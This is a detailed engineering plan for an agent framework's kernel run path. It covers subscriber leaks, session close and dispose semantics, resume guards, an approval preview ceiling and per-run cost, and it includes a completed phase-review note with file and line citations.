# Phase 21 Part C — kernel run path: session lifetime, run guards, a bounded approval preview, per-run cost, and a run scope

## Objectives

- Stop a session from keeping every subscriber it ever had (kernel-run K4). `EventSubscriber.close()` (`src/agent-session/event-subscriber.ts:118-121`) never calls `onClose`; only `return()` (`:81-85`) and an overflow (`:114-115`) do. `stream()`, `resume()` and every run-end close call `close()` (`src/agent-session/session.ts:793`, `:802`, `:974`, `:986`, `:1291-1293`), and a `for await` that ends because the iterator finished never calls `return()`, so each subscriber stays in `session.subscribers` (`:153`, `:702-703`) and is pushed every later event.
- Make `session.close()` and `agent.dispose()` end a live run before they report done (K6, K7), refuse new work on a closed handle, close sessions concurrently on dispose (P2), and give hosts `await using` for handles (K17).
- Stop a throw between claiming a run and its `try` from wedging the session (K5), and keep a resumed run's wall-time counter (K15).
- Refuse `checkout()` during a run (K9); stop a refused concurrent `run()` from emitting `run.failed` into the live run (K13); leave the session unchanged when `resume()` is refused (K14).
- Answer each call of a stopped parallel round with its own error, and answer a dispose abort per call on the parallel path as the serial path does (K12).
- Replace the in-memory `dispatched` mark with the consumed-approval set the driver path already uses (K16; Task 1 found it has readers).
- Stop a throwing `tool.call` handler's error text from reaching the model (S2).
- Show the whole redacted call in the kernel's own `host.ui` confirm, or do not prompt (REPORT §2.2, the kernel instance of ext-orchestration S1).
- Make the per-run kernel cost stop growing with the branch (P1), then split the `RuntimeAgentSession` class, `assembleRoundContext` and `dispatchToolCallInScope` (C1, C2, C3) and remove the area's duplicates and dead code.

## Expected Outcome

- A session with 200 finished `stream()` calls and 100 finished `subscribe()` + `run()` pairs has `subscribers.size === 0`.
- `session.close()` during a run aborts the run with reason code `session_closed`, waits for it to settle (bounded by `limits.backgroundSettleMs`), and only then reports the session closed. `agent.dispose()` sees such a session and no tool executes after `dispose()` begins. `run`, `stream`, `resume`, `continue`, `continueStream`, `steer`, `compact` and `checkout` on a closing or closed handle throw `SessionClosedError` (`ERR_PRISM_SESSION_CLOSED`).
- `Session` is `AsyncDisposable`: `await using session = await agent.session()` closes it at scope end. `agent.inspect()` reports the number of open handles.
- A stored suspension with `deadlineAt: "not-a-date"` or a negative counter fails `resume()` with `AgentRunStateError` before any state changes, and the next `run()` on the same object works. A resumed run's `wallTimeMs` continues from the stored value.
- `checkout()` during a run throws; a refused concurrent `run()` throws without emitting; a refused `resume()` leaves loaded skills and other session state as they were.
- A throwing `tool.call` handler denies the call with `"<package>:tool.call failed"`; the error text reaches `hook.error` observers only.
- The kernel's `host.ui` confirm shows the redacted arguments as sorted, indented JSON up to `ceilings.askPreviewChars` (default 32,768). A call whose preview would be longer is not prompted: it suspends (or is denied under `approvals: "deny"`).
- On the probe fixture (one tool call per run, compaction off), per-run kernel time at 12,000 branch entries is within 3× the time at 400 entries (today 28.8 ms vs 2.2 ms, 13×).
- `session.ts` holds no per-run `active*` fields: a `RunScope` object is created at run start and dropped whole at run end.

This plan implements roadmap **Phase 21 Part C** (entry written by plan 253 Task 2; Phase 21 does not exist in `roadmap.md` until that task lands). **Released after 0.15.0; no version bump or publish.** It changes kernel contracts — when `close()` resolves and what a closed handle accepts, a new error class and abort code, `Session` as `AsyncDisposable`, a new ceiling, the `tool.call` throw reason, the concurrent-`run()` event rule, and a new `AgentInspection` field — so **Task 1 is the phase review**. Dependencies: plan **241** Task 9 (the `run_checkpoint` resume claim in `prepareResume`, one `allow_once` per replay) before Tasks 6 and 8; plan **243** Task 2 (the call-id set built in the history-repair pass) before Task 11, Task 4 (deletes `observingHookError`) and Task 5 (the size fallback in `dispatchToolCallInScope`) before Tasks 12 and 13; plan **247** Task 2 (`session.closed` fires when the last handle of an id closes) before Tasks 2–5, which build on that rule. Not in this plan: kernel-run K8 (abort-aware provider streams and hook time limits) and K11 (tool result cap) go to plan 276, K10 (trace id) to plan 269. The probes are in the git-ignored `code-reviews/2026-12-05-non-memory/probes/kernel-run/`; each task restates its scenario and turns the probe into a named test first.

Cost knobs: Task 4 makes `close()` and `dispose()` wait for a live run, up to `limits.backgroundSettleMs` per session (default unchanged); Task 10 adds `ceilings.askPreviewChars`. No new model calls or store writes.

## Tasks

- [x] Task 1: Phase review (read-only)
  - Acceptance Criteria:
    - Functional: The task note records, citing `file:line` from the tree after plans 241, 243 and 247:
      - (a) **Subscribers.** Every `new EventSubscriber(` (`session.ts:702`, `create-agent.ts:316`), every `close()` / `return()` / `closeRunSubscribers()` / `closeSubscribers()` call, and whether any caller relies on a closed subscriber staying in the set (expected: none).
      - (b) **Close and dispose.** `close()`/`closeSession()` (`session.ts:929-952`) as plan 247 Task 2 left them; `dispose()` (`create-agent.ts:391-405`); `reload()`'s active-run check (`:337`, `:363`); every caller of `session.close()` in `src/`, `packages/hosts/`, `packages/extensions/` (delegate, workflows), `apps/prism-agent`; which of them close a handle while a run is live and expect it to continue (expected: none).
      - (c) **Methods on a closed handle.** For each `Session` member, what happens today after `close()` (a run, a resume, a steer, a fork, a read), and which ones Task 4 refuses. Whether any host or package calls a read (`entries`, `messages`, `fork`) on a closed handle (those stay allowed).
      - (d) **`AsyncDisposable`.** That `Symbol.asyncDispose` and the `AsyncDisposable` interface type-check under the root and package `tsconfig`s (`target: ES2022`, `types: ["node", …]`), and that Bun's version floor (1.4.4) runs `await using`.
      - (e) **Run start.** Every statement between `session.activeRun = controller` (`assemble.ts:829`) and the `try` (`:886`) that can throw; every writer and reader of the `active*` fields (`session.ts:157-283`, `assemble.ts:829-883`, `persist.ts:320-381`) — the inventory Task 12 moves into `RunScope`.
      - (f) **Resume.** `prepareResume` as plan 241 Task 9 left it: the order of the scope check, `restoreRunSessionState`, `resolveRunDecisions`, the fingerprint check and the claim; whether `resolveRunDecisions` reads anything `restoreRunSessionState` sets.
      - (g) **Durable mark.** Every reader of `PendingToolCall.status` and `pending.status` (today none outside `parseAgentRunState`, `src/agent-run-state.ts:299`) and of `serializeDurableMark` (`tool-round.ts:92`, `:567`); whether plan 241's claim makes the mark redundant.
      - (h) **History passes per run.** Where `repairUnansweredToolCalls` runs (run start, rebuild), where plan 243 builds its call-id set, and every per-turn walk of the whole branch (`content.ts:153-155`, `assemble.ts:81-85`, `input.ts:172`, `session-stores.ts:367-379`, `helpers.ts:164`).
      - (i) **Contracts touched**, each classified as *expressible with what exists* or *kernel addition* (kind, payload, error policy): `SessionClosedError` and the `session_closed` abort code; `Session extends AsyncDisposable`; `AgentCeilings.askPreviewChars`; `AgentInspection.sessions`; the `tool.call` throw reason; the concurrent-`run()` rule. Expected: all are changes to existing kernel types; no new hook, slot or primitive.
    - Performance: n/a — read-only.
    - Code Quality: Each finding that changes Tasks 2–14 is written as "Task N assumed X; the code does Y; Task N changes to Z".
    - Security: Records whether any consumer would let a closed handle keep running tools after `dispose()` (the property docs/agent.md:397-406 promises).
  - Approach:
    - Documentation Reviewed:
      - `code-reviews/2026-12-05-non-memory/areas/kernel-run.md` (K4–K7, K9, K12–K17, S2, P1, P2, C1–C3, simplification list); REPORT §2.2, §3.5, §4, §5
      - `docs/agent.md` (sessions, `close`, `dispose` at `:390-406`), `docs/events.md`, `docs/hooks.md:89`, `:118`, `docs/host.md` (`confirm`), `docs/limits.md`
      - Plans 241 Task 9, 243 Tasks 2/4/5, 247 Task 2
    - Options Considered:
      - Skip the review because each finding is local — rejected: Tasks 4, 5 and 10 change what hosts can rely on (close, dispose, the confirm), and Task 12 moves every per-run field; the inventory must exist first.
    - Chosen Approach:
      - Read, record, then confirm or re-cut Tasks 2–14.
    - API Notes and Examples:
      ```bash
      timeout 60 graft callers closeSession --depth all
      timeout 60 graft grep "new EventSubscriber("
      timeout 60 graft grep "activeRun"
      ```
    - Files to Create/Edit:
      - `plans/255-…md`: the task note only
    - References:
      - kernel-run K4, K5, K6, K7, K9, K12, K13, K14, K15, K16, K17, S2, P1, P2, C1, C2, C3; REPORT §2.2 (kernel approval preview); plans 241, 243, 247
  - Test Cases to Write:
    - none — read-only
  - Documentation/Wiki Assessment:
    - Public API or behavior impacted: no
    - Docs pages to create/edit:
      - none — the review changes no behavior
    - `docs/index.md` update: no
    - Documentation structure reference: `.agents/skills/create-plan/references/prism-wiki.md`
  - Notes (executed 2026-12-12):
    - **Method.** I read the tree at HEAD `8adbf977` (0.15.0 published; plans 241, 243 and 247 are all checked) plus the uncommitted working tree. Three read-only reviewers ran in parallel, one on (b)+(c), one on (e)+(f)+(g)+K15, and one on (h)+Task 14. I covered (a), (d), (i) and the Task 7/9/10 spans myself, and re-checked the reviewers' load-bearing claims at source:
      - `session.ts:860-903`, `:963-996`
      - `assemble.ts:844-866`
      - `create-agent.ts:392-408`
      - `loop/run-controller.ts:401-421`
      - `run-limits.ts:448-458`
      - `delegate/src/runtime.ts:850-862`

      One reviewer briefly created and then deleted an empty `src/__tests__/zz-probe-tmp.test.ts`; the probes ran from the scratchpad. No repo file changed except this plan. Almost every line number in Tasks 2–14 has drifted; the current ones are below, and the task texts were updated where the change matters.
    - **(a) Subscribers.**
      - **Constructors.** `new EventSubscriber(` appears twice: `session.ts:709` (`createSubscriber`; `subscribe()` is `:704`) and `create-agent.ts:317` (`agent.subscribe()`).
      - **Close paths.**
        - `close()` (`event-subscriber.ts:118-121`) never calls `onClose`.
        - `return()` (`:81-85`) calls `close()` and then `onClose`.
        - Overflow (`:113-115`) calls `close()` and then `onClose`.
        - Callers of `close()`: `resume` stream at `session.ts:802` and `:811`, `ownedStream` at `:1018` and `:1030`, `closeRunSubscribers` at `:1335-1336` (called from `persist.ts:414`), `closeSubscribers` at `:1339-1341` (deletes nothing per entry, then `clear()`), and dispose's agent subscribers at `create-agent.ts:405`.
      - **Iteration safety.** Removing an entry from a `Set` while iterating it is safe in JS, so `closeRunSubscribers` can let `onClose` delete.
      - **No caller relies on a closed subscriber staying in the set.** The only test that reads the set is `leak-sessions.test.ts:15`, and it expects removal, through `return()`.
      - **Task 2 changes.**
        - The new cases go into the existing `src/__tests__/leak-sessions.test.ts` (the N=200 harness) instead of a new `session-subscribers-released.test.ts`.
        - The overflow path drops its explicit `onClose()` along with `return()`'s, so `onClose` is called only from `close()`.
    - **(b) Close and dispose.**
      - **`close()`** is at `session.ts:971-974` (`closing ??= closeSession()`). `isClosing()` is at `:966`.
      - **`closeSession()`** (`:980-996`) runs these steps in order:
        1. Closes children with `allSettled` (`:982`).
        2. Waits for `ready()` (`:985`).
        3. Runs the background settle (`:986`).
        4. In `finally`: `registry.delete(this)` returns the remaining count, and `session.closed` fires only at 0 (plan 247, `:990-992`). Then subscribers close (`:993`) and the parent link goes (`:994`).
        - It never aborts or awaits a live run.
        - The doc comment at `:977` claims close "removes this session's pack hooks"; no code does. Task 4 corrects the comment.
      - **`dispose()`** is at `create-agent.ts:392-408`. It aborts every open handle with `agentDisposedAbort()` (`:399`, built at `:53-55`), then closes them **sequentially** (`:400`).
      - **`reload()`** checks for active runs at `:338` and `:364`.
      - **`limits.backgroundSettleMs`** resolves through `resolveBackgroundSettleMs` (`run-limits.ts:82-87`, default 5,000 ms). Its only use is `session.ts:986`.
      - **Callers of `close()`.** None closes a handle while expecting its run to continue, except one:
        - These close only after their run or read settles: delegate `runtime.ts:626/657/686/713/764/786`, workflows `command.ts:51`, headless `scheduler/firing.ts:64`, `scheduler/index.ts:395/425`, `authority.ts:45`, `recover.ts:118`, `resume.ts:106`, evals `toolless-session.ts:35`, devtools `serve.ts:145/162/213` (reads only), and the reference-host scenarios.
        - These hosts already abort a busy handle before closing it: ag-ui `handler.ts:224`, `:309-310`; acp `serve.ts:137-138`, `:158-159`; remote `serve.ts:261-263`.
        - mcp-server `serve.ts:177` closes without aborting, so under Task 4 an in-flight call is now aborted. That is intended, and the changelog says so.
        - **The exception is an async delegation** (`delegate/runtime.ts:856-859`). The child session is a parent child, and its run is tracked as *parent background work*. `closeSession` closes children (`:982`) **before** the background settle (`:986`). Under Task 4 as written, the child close would abort the delegated run at once, and async delegations would lose their `backgroundSettleMs` grace.
      - **Task 4 changes to:** `closeSession` aborts its own live run, then runs the background settle, then closes children, then the rest. Children still close before the registry removal and `session.closed`, so plan 232 Task 2's rule ("none outlives the session it charges") holds.
      - **Not in scope:** workflow agent nodes (`workflows/src/agent-node.ts:76-79`) never close their child handles, so only `dispose()` reaches them. That goes to Further Actions.
    - **(c) Methods on a closed handle.**
      - **The interface is `src/contracts-run-state.ts:348-442`, not `contracts-core/agent.ts`.** Task 4 puts `SessionClosedError` beside `AgentDisposedError` (`contracts-core/agent.ts:239-252`); Task 5 edits `Session` in `contracts-run-state.ts`.
      - **Today, after `close()`:**
        - `run`, `stream`, `continue`, `continueStream`, `resume`, `compact`, `checkout` and `steer` all work. There is no closing check in `runInternal` (`session.ts:947-963`) or `executeRun`. A probe ran a tool on a closed handle and the run completed.
        - `subscribe()` works but registers *after* `closeSubscribers()`, so that subscriber never ends.
        - `fork()` works and registers the fork in `openSessions` (`:1158-1159`) with no disposed check. It even succeeded after `dispose()`.
        - Reads (`entries`, `messages`, `leafId`, `contextMeter`, `limits`) and `abort()` work.
      - **Flags.** There is only `closing`; there is no `closed` flag.
      - **Close-then-read callers exist and stay allowed:** `loop-conformance.ts:219`, `run-limits.test.ts:527`→`:542`, `session-state-background.test.ts:589`. No test asserts that a closed handle can still run.
      - **Task 4 adds:**
        - `subscribe()` on a closing or closed handle returns an iterator that is already done and is never added to the set.
        - `fork()` after `dispose()` throws `AgentDisposedError`.
        - `fork()` on a closed handle stays allowed, because it is a read that opens a new handle.
    - **(d) `AsyncDisposable`.** Root and package tsconfigs use `target: ES2022` with no `lib`, and `types: ["node", …]`. `@types/node` supplies `Symbol.asyncDispose` and the `AsyncDisposable` interface. I checked this with a scratch module under `src/`, deleted afterwards:
      - It declared `interface H extends AsyncDisposable` and used `await using` in a block and in a throwing `try`.
      - `tsc --noEmit -p tsconfig.json` reported no errors.
      - Bun 1.4.5 ran it as `body, closed, closed, caught`, so disposal also runs on a throw.

      The floor is 1.4.4; Bun has run `await using` since well before it. Task 5 goes as written.
    - **(e) Run start** (`executeRun`, `assemble.ts:806`).
      - **Order.** The refusals come first: durable validation `:818-843`, active run `:846-850`, shared-state loop `:853-857`, session limits `:859`. Then `bridgeAbort` at `:862`, **the claim at `:863`**, and the `try` at `:921`.
      - **Between the claim and the `try`, these can throw:**
        - `session.runRedactor(...)` at `:869`; a package redactor factory can throw.
        - `invalidateSnapshot()` at `:881`.
        - **`new RunLimitTracker` at `:899-913`, the real one.** It throws `TypeError` on bad counters (`run-limits.ts:403-407`), an unparseable `deadlineAt` (`:414`), malformed `toolRoundDigests` (`:399-401`), and an invalid session deadline (`:418-420`).
        - `setRunExceededHandler` at `:910`.
        - `strategyStateRuns.set` at `:920`.

        A throw there leaves `activeRun` set and the abort listener attached, because `cleanupSignal` runs only from `cleanupRun`.
      - **On resume it is worse.** `prepareResume` appends the claim entry (`session.ts:894`) *before* `executeRun`, so a tracker throw both wedges the handle and spends the suspension.
      - **Task 3 holds.** Parse-time validation in `parseAgentRunState` (called from `pendingSuspensionOf`, `session.ts:863`) is what makes a corrupt state fail before the claim.
      - **Per-run state inventory for Task 12.** Declarations are at `session.ts:159-207` and `SessionHost` `types.ts:63-129`. `cleanupRun` is `persist.ts:337-416`. Fields:
        - `activeRun` (cleared only if it is still this controller, `P351`), `activeRunId`
        - `activeProviderTurnAbort`, `pendingSoftInterrupt`, `pendingSteers` / `pendingSteerBytes`
        - `activeRedactor`, `activeProvider`, `activeLedger`, `activeEffectStore`, `activeOwnership`, `activePrincipal`
        - `activeChargeTo` (declared only on `SessionHost`, `types.ts:83`), `activeIdempotencyKey`
        - `activeDurable` (kept after a suspension on purpose), `activeLoopCheckpoint`, `activeGatedRound` / `activeNestedRound`
        - `activeRunMessages`, `activeMetadata` / `activePromptVersion`, `activeLimits` (disposed), `activeRecentToolCalls`, `activeLimitOutputBuffer`
        - `activePackageUsage` (written inside the `try`, `A937`), `activeToolCallIds`, `activeLoop`, `activeLoopHistory`, `activeToolNames`, `activeRunSkills` / `tailSegments`
        - `activeLoopTurn` (reset at run start `A467`, never cleared)

        These are not run state and stay on the session:
        - `activeInputMeter`, kept so `contextMeter()` still answers after the run, and cleared by `compact`
        - `requestOverheadTokens`
        - `pendingSuspendedRun`
        - `tipConflict`

        Task 12 moves the run fields into `RunScope`. A suspended run's `activeDurable` becomes the kept `RunScope`'s durable part, or a session field named for it.
    - **(f) Resume** (`prepareResume`, `session.ts:828`; the `claimSuspension` guard at `:839`/`:848`).
      - **Order:**
        1. `ready`, then session limits (`:856-857`)
        2. Scope (`:860-861`)
        3. Parse via `pendingSuspensionOf` (`:862-863`)
        4. `activeRun` (`:864`)
        5. `resolveRunDecisions` (`:867`)
        6. Missing decisions (`:873`)
        7. Fingerprint (`:880`)
        8. Claim checkpoint and `appendClaim` (`:886-894`)
        9. **`restoreRunSessionState` (`:895`)**
        10. Memory cell (`:897-903`)
      - **What decision resolution reads.** `resolveRunDecisions` (`agent-approval.ts:56`) reads only the agent, the stored state, active tools and ceilings. It reads nothing the restore sets, which is only loaded skill names and bodies (`agent-run-restore.ts:27-37`).
      - **Task 6 assumed the restore runs before the refusals. It already runs after all of `prepareResume`'s refusals and after the claim.**
      - **The real K14 gap is refusals that run *after* the claim and the restore:**
        - in `runInternal`: reloading (`:953`), scope (`:959`), `chargeTo` (`:960`), skills (`:961`)
        - in `executeRun`: `RunOptions.model`/`effectStore` on a durable run (`A821-822`), the loop durability check, the active-run check (the `:864` check is followed by awaits, so a concurrent `run()` can claim first), the second session-limits check, and the tracker throws
      - **What such a refusal costs.** Each one leaves the claim entry on the branch, so the suspension is spent. It also leaves the restored skills.
      - **Task 6's K14 changes to:** every refusal that `runInternal`/`executeRun` can raise for a resume is checked in `prepareResume` before the claim. The session is reserved before the first await, so a concurrent `run()` cannot slip in. The test uses a refusal that today comes after the claim (a reload in flight, or `RunOptions.model` on resume), and asserts no claim entry, the suspension still resumable, and loaded skills unchanged.
      - **`continue()`** (`:913-938`) writes no claim and never restores, so it is unaffected.
    - **K15.**
      - `RunLimitTracker` spreads `options.snapshot` into its counters (`run-limits.ts:385-398`), so a missing member is 0, and it validates them (`:403-407`).
      - A restored `deadlineAt` wins (`:409-415`).
      - `snapshot()` (`:451-457`) reports `ceil(now - startedAt)` and ignores the restored `wallTimeMs`: **wall time restarts at 0.**
      - `parseAgentRunState` (`agent-run-state.ts:270`) checks only that `counters` is truthy (`:286`) and does nothing with `deadlineAt`.
      - Task 3 goes as written, with the line updates.
    - **(g) Durable mark.**
      - **Where it is written.** `serializeDurableMark` (`tool-round.ts:92`) and the `beforeExecute` mark (`:583-608`) write through `persistDurable` (`persist.ts:73-80`) to `activeDurable.options.cell`. Every cell is `createMemoryRunStateCell()` (`session.ts:887`, `:897`, `:934`; `persist.ts:125`, `:201`), so the mark is never stored.
      - **Task 8 assumed no reader. The code reads `status === "ready"` on the live state during the resumed run:**
        - `assemble.ts:131-133` `resumedAsk`. Its own comment (`:121-123`) says plan 241 Task 9 spends an `allow_once` on the kernel path through this mark.
        - `assemble.ts:693-694` `externalCallId`.
        - `tool-round.ts:651` and `:664` in the replay.

        The plan's grep (`'"dispatched"'`) missed them because they compare against `"ready"`.
      - **What deleting the mark would break.** A provider that repeats an approved call id after it ran would match the `allow_once` again and execute twice. `resume-once.test.ts:120` (`allow_once_runs_once_when_the_provider_repeats_the_call_id`) guards this.
      - **Task 8 changes to:** replace the mark with the in-memory `ctx.consumedResumed` set the driver path already uses (`assemble.ts:178`). Every `status === "ready"` reader checks the set instead. The mark write, `serializeDurableMark`, and the per-call cell rewrite are deleted.
      - **Tests.** `tool-parallel-rounds.test.ts:297-313` (`resumed_round_marks_each_pending_call_dispatched`) unit-tests the deleted function and is replaced by a consumed-set case. `resume-once.test.ts:120-131` and `resume-gate-integrity.test.ts:185` stay green. No `parallel_approved_calls_…` test exists yet; Task 8 writes it.
    - **(h) History passes per run.**
      - **Repair.** `repairUnansweredToolCalls` (`history-repair.ts:32`) has one caller, `replaceHistory` (`session.ts:1737`). That is reached at run start (`rebuildHistory`, `assemble.ts:397`), at checkout (`session.ts:1109`), and after compaction (`:1411`, `:1429`, `:1611`).
      - **Task 11 assumed per-turn rebuilds within a run; there are none.** The cost is one full walk per run start. Incremental repair therefore needs state on the *session*, kept across runs and keyed to the leaf and tip, and dropped by compaction, checkout or a tip conflict.
      - **Plan 243's call-id set.** `RunToolCallIds` (`assemble.ts:390-394`) is filled by the same walk (`history-repair.ts:35`, `:48`) and extended on append (`session.ts:1402`) and per turn (`provider-round.ts:394`).
      - **Per-turn whole-branch walks:**
        - **Capability check.** `assertMessagesSupportModelCapabilities` (`content.ts:168-172`) makes `filter` + `flatMap` copies (`:153-155`) *before* the early return (`:159`). It is called from `assembleProviderInput` (`input.ts:292`) and again in `provider-kit/media.ts:111` (`anthropic-messages`, `systemone`, `ollama-cloud`), which has its own `flatMap` at `:112`.
        - **`requestOverheadTokens`** (`assemble.ts:82-86`) runs on every `send` (`:629`).
        - **`flattenInputGroups`** (`input.ts:177-179`) spreads 6 arrays after `input.ts:161` already copied the history.
        - **`extendSnapshot`** (`session-stores.ts:367-379`) copies three arrays per append. The caller also `structuredClone`s the entry (`session.ts:1699`). The comments at `:322` and `:362` that claim "O(1)" are false.
        - **`memoPartBytes`** (`helpers.ts:176-184`) is memoized, but `requestBytes` iterates every message per request (`:202`).
        - **Not in the plan:** `resolveAutoCompact` runs `estimateAssemblyTokens(snapshot.messages)` over the branch per turn whenever compaction is on (`session.ts:1458-1463`). The probe has compaction off, so it does not show there, but it is the same class of cost. Task 11 adds it, keyed by snapshot identity.
      - **No context window.** The default trigger is `input_ratio` 0.8 (`contracts-core/compaction.ts:71`; used at `session.ts:1479`). With no context window, `:1484-1491` sets no trigger and posts one `kernelNote` (`:1523-1530`). `docs/agent.md:28` does not mention that case.
      - **Budgets and tests.** `budgets.json:399-402` sets `maxGrowthRatio` to `{ memory: 10, sqlite: 10 }`. `benchmark-session-turn.test.mjs` exists. `history-repair.test.ts` already exists (Task 11's "existing" is right; only `run-cost-growth.test.ts` is created).
    - **(i) Contracts touched.** All are changes to existing kernel types. There is no new hook, slot or primitive.
      - `SessionClosedError`: a new error class in `contracts-core/agent.ts`, a root export, and a compat-baseline line.
      - The `session_closed` abort code: a `run.failed` code, and (new finding, below) a tool-result error code from `RunController`'s abort deny.
      - `Session extends AsyncDisposable`: `contracts-run-state.ts`.
      - `AgentCeilings.askPreviewChars`: `contracts-core/agent.ts:343` plus `CEILING_NAMES` and `defaultCeilings` in `run-limits.ts:95-138`.
      - `AgentInspection.sessions`: `agent/inspect.ts:42`. `InspectSources` has no session registry today; Task 5 threads an open-handle count in.
      - The `tool.call` throw reason: `hooks/bus.ts:303-305`, still a deny.
      - The concurrent-`run()` event rule: `assemble.ts:846-850` stops emitting.
    - **Security.** Yes, today a consumer can let a closed handle keep running tools after `dispose()`, which breaks the promise at `docs/agent.md:411-420`.
      - `dispose()` aborts only handles in `openSessions`, and a closed handle has already left it.
      - A probe ran a tool on a closed handle. After `dispose()`, a fresh `run()` failed only because the provider package was gone.
      - **The second gap is the dispose-wins rule.** "A dispose abort still wins over a close abort" cannot hold: `AbortController` keeps the first reason, so `dispose()`'s `abort(agent_disposed)` is a no-op on a run already aborted with `session_closed`. The tool deny keys on `code === "agent_disposed"` only (`loop/run-controller.ts:401-404`, `:418`, `:515`; `loop/dispatch.ts:22-24`, `:53`). A loop that ignores its signal could then execute tools on a closed handle during the bounded wait.
      - **Task 4 changes to:** one terminal-abort predicate (`agent_disposed` or `session_closed`) drives the `RunController` deny and the dispatch per-call rule. Each denies with its own code. The run ends with whichever reason came first, and the "dispose wins" criterion is dropped.
    - **Other findings that change tasks:**
      - **Task 4.** Keeping a handle in `openSessions` until its run settles also moves `session.closed`, because the `registry.delete` count drives the emit. `session.closed` fires when the handle leaves the registry, which can be after `close()` resolved once the bound expired. The docs say so.
      - **Task 7.** It runs after Task 4 and uses Task 4's terminal-abort predicate. The parallel path (`dispatch.ts:72-131`) uses `firstFailure` for every claimed call (`:123`) and throws on a dispose abort (`:89`), as the plan says.
      - **Task 9.**
        - `decide` is at `bus.ts:291-310`, and `onEvent` is in scope (`:221`).
        - Two tests assert the old reason and are updated in the task: `hook-bus.test.ts:204-221` and `:469` (`"pkg-b:tool.call: boom"`).
      - **Task 10.**
        - The constant and the preview are at `assemble.ts:99-112`, the confirm at `:199-204`.
        - `resolveCeilings` (`run-limits.ts:145-166`) accepts any positive safe integer and has no per-key range, and the owner rule (plan 239, "host value is the cap") forbids hard caps on host-set values. **Task 10 changes to:** `askPreviewChars` is validated like every other ceiling (a positive safe integer, default 32,768), with no 1,024 floor or 1,048,576 cap. The approval package's config schema keeps its own range.
        - `ceilings.test.ts:51` compares against `resolveCeilings()` and needs the new key.
      - **Task 11.** Covered in (h): repair state lives on the session across runs, `resolveAutoCompact` is added, and the `extendSnapshot` comment is fixed.
      - **Task 12.**
        - `session.ts` is 1,992 lines.
        - `assembleRoundContext` is `assemble.ts:342-~735`.
        - The inventory is in (e).
      - **Task 13.** `dispatchToolCallInScope` is `tools.ts:417-578`.
      - **Task 14:**
        - **`keepLinksEntry` (`session.ts:1882`) is not a newest-first helper.** It takes the *oldest* match and *prepends* its id. Only `keepNewestRunCheckpoint` (`:1845`) and `keepNewestSessionLimits` (`:1863`) merge into one predicate helper; links stays its own function, or the helper takes `pick: "newest" | "oldest"` and a placement.
        - **`isCompactionEntryData`.** The stricter copy (`compaction.ts:110`, which also checks `strategy`/`trigger`) wins. It is already used by `session.ts:1585`/`:1895` and by the SQLite/Postgres tail reads (`store-codecs/src/branch-tail.ts:27`). The memory store's looser copy (`session-stores.ts:775`, used at `:170`, `:224`, `:329-330`) breaks parity. No store test depends on it.

          Importing it into `session-stores.ts` would close a cycle (`compaction.ts:6` imports `session-stores.ts`), so the one definition moves to `session-stores.ts` and `compaction.ts` imports it.
        - **`throwIfAborted`.** `loop/dispatch.ts:18-20` becomes the one definition. `helpers.ts:152` imports it, because `helpers.ts:16` already imports `../loop/index.js`; the reverse import would cycle. Other private copies (`tool-effects.ts:435`, `provider-kit/transport.ts:442`, `testing/memory-event-source.ts:540`) are outside the run path and stay.
        - **`isRunControlError`** (`dispatch.ts:195-201`) replaces the combined check at `tools.ts:490`, not `:724-734`. The single-purpose `isSuspended` (`:488`) and `isDelegationSuspended` (`:550`) stay.
        - **`ALL_TOOL_CAPABILITY_KINDS`**: `tools.ts:127` and `assemble.ts:91`.
        - **Dead code:** `_lastAssistantText` is `assemble.ts:294-302`. The `_metadata` parameter is at `session.ts:1360`, `types.ts:130` and the caller `assemble.ts:699`.
        - **`idempotencyKey` is reachable.** All four stores dedup before the tip check, and store conformance (`testing/store-conformance.ts:282-288`) requires it:

          | Store | Where |
          |---|---|
          | Memory | `session-stores.ts:548-553` |
          | SQLite | `persistence.ts:707-716` |
          | Postgres | `persistence.ts:1268-1270` |
          | JSONL | `jsonl-store.ts:400` |

          It is reached when two handles or processes at one tip share a key, and when an agent-level `config.idempotencyKey` meets `checkout()` to a parent where an earlier run appended with that key. In the second case a deliberate branch is rejected as a duplicate, and `session.ts:1686` does not record a `tipConflict`.

          **Task 14 changes to:** keep the dedup everywhere, document in `docs/agent.md` what the key does (a duplicate append rejects with `idempotencyDuplicate`; the ledger correlates runs), and pin it with a conformance-backed test. The checkout misfire goes to Further Actions as an owner call.
      - **Task 5.**
        - `fork()` registers at `session.ts:1158-1159`.
        - The backlog entry is `plans/backlog.md:386`.
        - No example opens a session per request itself; `examples/ag-ui-server.ts` goes through the AG-UI host, which has closed handles since plan 247. The tentative example edit is dropped.

- [x] Task 2: A closed subscriber leaves its session's subscriber set
  - Acceptance Criteria:
    - Functional:
      - `EventSubscriber.close()` calls `onClose` once (guarded by `closed`), so every path that closes a subscriber — `return()`, overflow, `stream()`/`resume()` finally blocks, `closeRunSubscribers()`, `closeSubscribers()` — removes it from its owner's set. `return()` and the overflow path call `close()` only (Task 1: both call `onClose` themselves today).
      - The same rule removes closed `agent.subscribe()` subscribers from the agent's set (`create-agent.ts:316-318`).
      - Scenario (probe `kernel-run/p2.ts`): a memory-store session; 200 `stream("x")` calls read to the end, then 100 rounds of `subscribe()` with a consumer that reads until done plus `run("y")`. Today `subscribers.size` is 200, then 300, and each later event is pushed to every one. After the fix it is 0 after each phase.
    - Performance: Per-event fan-out is O(live subscribers), not O(runs so far). No added cost.
    - Code Quality: The fix is in `EventSubscriber`; no caller adds its own `delete`.
    - Security: n/a — no trust boundary changes; a closed subscriber already received nothing.
  - Approach:
    - Documentation Reviewed:
      - `src/agent-session/event-subscriber.ts:53-121`; `src/agent-session/session.ts:697-705`, `:771-812`, `:960-996`, `:1288-1298`; `src/agent-session/create-agent.ts:315-319`, `:403-404`
      - Task 1 (a)
    - Options Considered:
      - Delete in `closeRunSubscribers`/`ownedStream` — rejected: four call sites, and `agent.subscribe()` would still leak through any path that calls `close()`.
      - Hold subscribers weakly — rejected: a live subscriber must not be collected while its consumer awaits `next()`.
    - Chosen Approach:
      - `close()` owns the removal.
    - API Notes and Examples:
      ```ts
      close(): void {
        if (this.closed) return;
        this.closed = true;
        for (const waiter of this.drainWaiters()) waiter.resolve({ value: undefined, done: true });
        this.onClose();
      }
      ```
    - Files to Create/Edit:
      - `src/agent-session/event-subscriber.ts`
      - `src/__tests__/event-subscriber.test.ts` (existing suite; new cases), `src/__tests__/leak-sessions.test.ts` (existing N=200 suite; new cases — Task 1 (a))
      - `CHANGELOG.md`
    - References:
      - kernel-run K4; probe `kernel-run/p2.ts`; REPORT §3.5; plan 247 Task 2 (per-request handles are dropped whole, so K4 did not block HP-01)
  - Test Cases to Write:
    - `close_calls_onClose_once` (added: `close()` twice plus `return()` releases once).
